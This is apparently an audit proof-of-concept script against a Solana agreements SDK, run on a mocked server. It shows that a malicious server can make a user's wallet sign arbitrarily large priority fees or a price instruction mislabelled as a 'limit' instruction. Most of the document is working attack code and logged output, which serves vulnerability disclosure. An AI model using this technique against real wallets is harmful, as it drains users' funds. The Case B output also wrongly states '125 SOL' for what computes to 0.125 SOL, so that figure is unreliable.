// PoC-01: server-controlled compute-budget values are never checked.
// verifySteps/#shape only check that a compute-budget ix is on the Compute
// Budget program with no accounts. It never reads the DATA: neither the
// price (microLamports) nor the limit, and it never checks that the data
// discriminator matches the ix NAME. A malicious server can therefore make
// the user's wallet sign a tx whose priority fee is arbitrary (here 0.25 SOL
// on a 10 USDC agreement at 1e9 microLamports; the value is unbounded, so any
// amount up to the wallet's whole SOL balance is possible) or smuggle a price ix under a "limit" name.
// The protocol-fee cap (#feeCap) covers only the quote's feeLamports, never
// the priority fee.
import * as h from "./harness.mjs";
import * as sdk from "../sdk/bull-solana-20261129-16c19398.mjs";

const COMPUTE_BUDGET = "ComputeBudget111111111111111111111111111111";
const now = Math.floor(Date.now() / 1000);

function baseAgreementStep() {
  const q = h.agreementQuote();
  const tx = h.buildAgreementTx(q);
  return { q, serverTx: h.toServerTx(tx) };
}

// --- Case A: explicit price ix, 1e9 microLamports (= 0.001 SOL per CU) ---
{
  const { q, serverTx } = baseAgreementStep();
  const priceIx = {
    name: "set_compute_unit_price",
    programId: COMPUTE_BUDGET,
    accounts: [],
    dataBase64: Buffer.concat([Buffer.from([3]), Buffer.alloc(8)]).toString("base64"), // placeholder, set below
  };
  const data = Buffer.alloc(9); data[0] = 3; data.writeBigUInt64LE(1_000_000_000n, 1); // 1e9 microLamports
  priceIx.dataBase64 = data.toString("base64");
  serverTx.instructions.unshift(priceIx); // price ix first
  const fetch = h.mockFetch({
    "POST /api/v1/agreements": () => ({
      cluster: "mainnet-beta", kind: "agreement", agreementId: `${h.payer.address}:7`,
      feeLamports: "1000", steps: [{ name: "createAgreement", transaction: serverTx }],
    }),
  });
  const { client, sent } = h.makeClient(fetch);
  try {
    const id = await client.agree({ payee: h.payee.address, asset: "usdc", amount: "10", terms: "test terms", expiryHours: 72, conditions: [{ type: "attest", by: h.arbiter.address }] });
    const units = 250000n; // SDK's default compute budget for agreement create
    const price = 1_000_000_000n;
    const priorityFee = (units * price) / 1_000_000n;
    console.log("CASE A SENT. agreementId:", id);
    console.log("  priority fee the wallet signed for:", priorityFee.toString(), "lamports =", Number(priorityFee) / 1e9, "SOL");
    console.log("  quote feeLamports was only 1000; #feeCap never sees the priority fee.");
    console.log("  captured ix:", JSON.stringify(h.summarizeTx(sent[0]).find((i) => i.name === "set_compute_unit_price")));
  } catch (e) {
    console.log("CASE A REJECTED:", e.code, "-", e.message);
  }
}

// --- Case B: ix NAMED set_compute_unit_limit whose data is a PRICE ix ---
{
  const { q, serverTx } = baseAgreementStep();
  const data = Buffer.alloc(9); data[0] = 3; data.writeBigUInt64LE(500_000_000n, 1); // discriminator 3 = PRICE, not limit
  const sneaky = { name: "set_compute_unit_limit", programId: COMPUTE_BUDGET, accounts: [], dataBase64: data.toString("base64") };
  // replace the genuine limit ix (first ix) with the mislabelled price ix
  serverTx.instructions[0] = sneaky;
  const fetch = h.mockFetch({
    "POST /api/v1/agreements": () => ({
      cluster: "mainnet-beta", kind: "agreement", agreementId: `${h.payer.address}:7`,
      feeLamports: "1000", steps: [{ name: "createAgreement", transaction: serverTx }],
    }),
  });
  const { client, sent } = h.makeClient(fetch);
  try {
    const id = await client.agree({ payee: h.payee.address, asset: "usdc", amount: "10", terms: "test terms", expiryHours: 72, conditions: [{ type: "attest", by: h.arbiter.address }] });
    console.log("CASE B SENT. agreementId:", id);
    console.log("  ix named set_compute_unit_limit actually carries discriminator 3 (PRICE), 5e8 microLamports =>",
      (250000n * 500_000_000n) / 1_000_000n + " lamports (125 SOL) priority fee. #shape never reads data[0].");
    console.log("  captured ix:", JSON.stringify(h.summarizeTx(sent[0])[0]));
  } catch (e) {
    console.log("CASE B REJECTED:", e.code, "-", e.message);
  }
}

// --- Case C: control — a normal step with a sane price (1 microLamport) is also sent, showing no bound exists either way ---
{
  const { q, serverTx } = baseAgreementStep();
  const data = Buffer.alloc(9); data[0] = 3; data.writeBigUInt64LE(1n, 1);
  serverTx.instructions.unshift({ name: "set_compute_unit_price", programId: COMPUTE_BUDGET, accounts: [], dataBase64: data.toString("base64") });
  const fetch = h.mockFetch({
    "POST /api/v1/agreements": () => ({
      cluster: "mainnet-beta", kind: "agreement", agreementId: `${h.payer.address}:7`,
      feeLamports: "1000", steps: [{ name: "createAgreement", transaction: serverTx }],
    }),
  });
  const { client, sent } = h.makeClient(fetch);
  try {
    await client.agree({ payee: h.payee.address, asset: "usdc", amount: "10", terms: "test terms", expiryHours: 72, conditions: [{ type: "attest", by: h.arbiter.address }] });
    console.log("CASE C SENT (control, 1 microLamport price). No upper bound is enforced anywhere.");
  } catch (e) {
    console.log("CASE C REJECTED:", e.code, "-", e.message);
  }
}
console.log("DONE poc-01");
